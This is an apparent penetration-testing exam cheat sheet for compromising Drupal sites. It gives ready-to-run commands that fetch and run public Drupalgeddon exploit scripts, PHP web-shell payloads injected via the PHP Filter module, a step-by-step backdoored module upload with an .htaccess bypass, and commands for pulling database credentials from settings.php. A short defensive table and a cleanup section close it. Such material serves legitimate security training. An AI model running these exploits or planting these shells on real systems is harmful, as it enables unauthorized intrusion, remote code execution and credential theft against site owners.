# 💧 Drupal
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** Target is identified as a Drupal CMS (commonly versions 7.x, 8.x, or 9.x).
>
> **FLOW:** ENUMERATE (`CHANGELOG.txt`, `droopescan`) → CHECK CVEs (Drupalgeddon) → GAIN ADMIN → ABUSE PHP FILTER / UPLOAD BACKDOORED MODULE → RCE
>
> **PRIMARY CHECKS:** `CHANGELOG.txt`, `droopescan`, `/admin/modules`, `CVE-2018-7600`, `CVE-2014-3704`
>
> **GOAL:** Achieve Remote Code Execution (RCE) by exploiting historical core vulnerabilities (Drupalgeddon series) or abusing administrative privileges to inject PHP via the PHP Filter module or malicious module uploads.

---

## 🎯 OBJECTIVE

Systematically compromise Drupal installations. Unlike WordPress or Joomla, Drupal lacks a simple "Theme Editor" for direct RCE. Exploitation requires leveraging specific core CVEs (the Drupalgeddon series), abusing the built-in PHP Filter module, or uploading backdoored contributed modules to achieve `www-data` execution and subsequent system compromise.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive Drupal Enumeration (Version, Modules, Themes)
droopescan scan drupal -u http://target.com --threads 10

# Search for known exploits based on discovered version
searchsploit "drupal 7.30"
```

## Manual

### Fingerprinting & Version Detection

```bash
# 1. CHANGELOG.txt (Most Reliable for older versions)
curl -s http://target.com/CHANGELOG.txt | head -n 5
# Expected: Drupal 7.30, 2014-07-24

# 2. Generator Meta Tag
curl -s http://target.com/ | grep -i generator

# 3. Node Enumeration (Discovering content and potential flags)
for i in {1..10}; do curl -s -o /dev/null -w "Node $i: %{http_code}\n" "http://target.com/node/$i"; done

# 4. Admin Panel Discovery
curl -I http://target.com/admin
curl -I http://target.com/user/login
```

> [!CHECK]  
> **Look for:**
> - Exact version numbers in `CHANGELOG.txt` to map to **Drupalgeddon** CVEs.
> - Accessible `/admin` paths (indicates potential misconfiguration or default creds).
> - Exposed `/modules/` or `/themes/` directory listings.

---

# 🧭 02 — DECISION TREE

```text
                     DRUPAL IDENTIFIED
                          │
                          ▼
                 Extract Version (CHANGELOG.txt)
                          │
                          ▼
                 Vulnerable to Drupalgeddon?
                 (CVE-2014-3704 / CVE-2018-7600)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Execute CVE PoC  Test Default/Weak Creds
              (Unauth RCE or   (admin:admin, etc.)
               Admin Creation)       │
                    │                ▼
                    ▼         Gain Admin Access?
              RCE Achieved          │
                                   YES
                                    │
                                    ▼
                         ┌──────────┴──────────┐
                         ▼                     ▼
                  PHP Filter Module     Backdoored Module
                  (Inject PHP in        (Upload .tar.gz with
                   Node Content)         shell.php & .htaccess)
                         │                     │
                         └──────────┬──────────┘
                                    ▼
                              Access Web Shell
                              (?cmd=id)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Drupalgeddon 2 (CVE-2018-7600)

> [!WHEN]  
> Target is running Drupal 6.x, 7.x, or 8.x (prior to 7.58 / 8.5.1). Allows **unauthenticated** RCE.

### EXPLOIT
```bash
# 1. Download the PoC
wget https://raw.githubusercontent.com/a2u/CVE-2018-7600/master/drupalgeddon2.py

# 2. Execute to verify vulnerability (creates a test file)
python3 drupalgeddon2.py
# Enter target URL when prompted: http://target.com/
# Check if hello.txt is created: curl http://target.com/hello.txt

# 3. Modify PoC to upload a PHP web shell
# Replace the `echo` command in the script with a base64 encoded shell:
# echo '<?php system($_GET["cmd"]); ?>' | base64
# PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==

# 4. Run modified exploit to drop `shell.php`
# 5. Execute commands
curl "http://target.com/shell.php?cmd=id"
```

---

## Attack Vector 2 — PHP Filter Module (Admin Access)

> [!WHEN]  
> You have valid administrator credentials. Drupal 7 includes the "PHP Filter" module (disabled by default); Drupal 8+ requires manual installation.

### EXPLOIT
1. **Enable Module:** Navigate to `/admin/modules` → Check **PHP filter** → Save configuration.
2. **Create Malicious Node:** Navigate to `/node/add/page` (Basic Page).
3. **Inject Payload:** 
   - **Title:** `Test Page`
   - **Body:** `<?php system($_GET['cmd']); ?>`
   - **Text format:** Select **PHP code** (Crucial step!).
4. **Save and Execute:**
   ```bash
   # Assuming the created node is /node/3
   curl "http://target.com/node/3?cmd=whoami"
   ```

---

## Attack Vector 3 — Backdoored Module Upload (Admin Access)

> [!WHEN]  
> PHP Filter is unavailable or restricted, but you have admin rights to install modules.

### EXPLOIT
```bash
# 1. Download a legitimate module (e.g., CAPTCHA)
wget https://ftp.drupal.org/files/projects/captcha-8.x-1.2.tar.gz
tar xvf captcha-8.x-1.2.tar.gz

# 2. Inject Web Shell & .htaccess bypass
cat > captcha/shell.php << 'EOF'
<?php system($_GET['cmd']); ?>
EOF

cat > captcha/.htaccess << 'EOF'
<Files "*.php">
    Require all granted
</Files>
EOF

# 3. Repackage the module
tar czf captcha-backdoored.tar.gz captcha/

# 4. Upload via Admin UI
# Navigate to /admin/modules → "Install new module" → Upload captcha-backdoored.tar.gz

# 5. Execute
curl "http://target.com/modules/captcha/shell.php?cmd=id"
```

---

## Attack Vector 4 — Drupalgeddon 1 (CVE-2014-3704)

> [!WHEN]  
> Target is Drupal 7.0 - 7.31. Allows **unauthenticated SQL injection** to create an administrator account.

### EXPLOIT
```bash
# 1. Download PoC
wget https://raw.githubusercontent.com/dreadlocked/Drupalgeddon/master/drupalgeddon.py

# 2. Create a new admin user
python2.7 drupalgeddon.py -t http://target.com -u hacker -p Pwn3d_123!

# 3. Login and proceed to Vector 2 or 3
curl -c cookies.txt -d "name=hacker&pass=Pwn3d_123!&form_id=user_login" "http://target.com/user/login"
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify RCE context
curl -s "http://target.com/node/3?cmd=id"
# Expected: uid=33(www-data) gid=33(www-data) groups=33(www-data)

# Verify DB access (via web shell)
curl -s "http://target.com/node/3?cmd=cat+/var/www/html/sites/default/settings.php" | grep database
```

> [!SUCCESS]  
> Commands execute as the web server user, or database credentials are successfully extracted from `settings.php`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Drupal tracks content and module installations. Leaving backdoored modules or malicious nodes is a major forensic artifact.

### Action
```bash
# 1. Delete malicious nodes via UI or DB
# 2. Uninstall and delete backdoored modules via /admin/modules
# 3. Remove uploaded shell files
rm /var/www/html/modules/captcha/shell.php
rm /var/www/html/modules/captcha/.htaccess

# 4. (Optional) DB Persistence Cleanup
mysql -u root -p -e "DELETE FROM users WHERE name='hacker';" drupal_db
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DRUPAL ATTACK CHAIN
│
├── 1. Enumerate: droopescan, check CHANGELOG.txt for exact version
├── 2. CVE Check: 
│      ├── Drupal 7.0-7.31? → Drupalgeddon 1 (SQLi → Admin)
│      ├── Drupal < 7.58 / 8.5.1? → Drupalgeddon 2 (Unauth RCE)
│      └── Patched? → Brute Force / Default Creds
│
├── 3. Admin Access Achieved:
│      ├── Enable PHP Filter → Create Node with <?php system() ?>
│      └── Upload Backdoored .tar.gz module (CAPTCHA + shell.php)
│
└── 4. RCE → Extract settings.php → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Version Check | `curl -s http://target/CHANGELOG.txt \| head -n 3` |
| Automated Enum | `droopescan scan drupal -u http://target` |
| Node Enum | `for i in {1..10}; do curl -s -o /dev/null -w "%{http_code}\n" "http://target/node/$i"; done` |
| Drupalgeddon 1 | `python2.7 drupalgeddon.py -t http://target -u hacker -p pass` |
| Drupalgeddon 2 | `python3 drupalgeddon2.py` (Interactive) |
| PHP Filter Payload | `<?php system($_GET['cmd']); ?>` (Set Text Format to "PHP code") |
| Backdoor Module | `tar czf backdoor.tar.gz captcha/` (Upload via `/admin/modules`) |
| Extract DB Creds | `cat /var/www/html/sites/default/settings.php` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Drupalgeddon CVEs | WAF alerts on malformed array payloads in `/user/register` | **Patch immediately.** Drupal core updates are critical. |
| PHP Filter Abuse | Audit logs showing "PHP code" text format usage | **Never enable PHP Filter** in production. Remove the module entirely. |
| Backdoored Modules | FIM (File Integrity Monitoring) alerts on `/modules/` directory changes | Restrict module installation to a single, highly monitored admin account. |
| Information Disclosure | Access to `CHANGELOG.txt` or `robots.txt` | Block access to `CHANGELOG.txt`, `README.txt`, and `.info` files via `.htaccess`. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Drupal is enterprise-grade, meaning its flaws are often architectural or historical.** You won't find a simple "Theme Editor" like in WordPress. You must rely on the **Drupalgeddon** series for unauthenticated access, or understand the **PHP Filter** and **Module Upload** mechanisms for post-authentication RCE. Always check `CHANGELOG.txt` first; a version like `7.30` is an immediate giveaway for CVE-2014-3704.

> [!TLDR]  
> **1. Check `CHANGELOG.txt` → 2. Exploit Drupalgeddon (if applicable) OR Brute Force → 3. Enable PHP Filter / Upload Malicious Module → 4. RCE → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

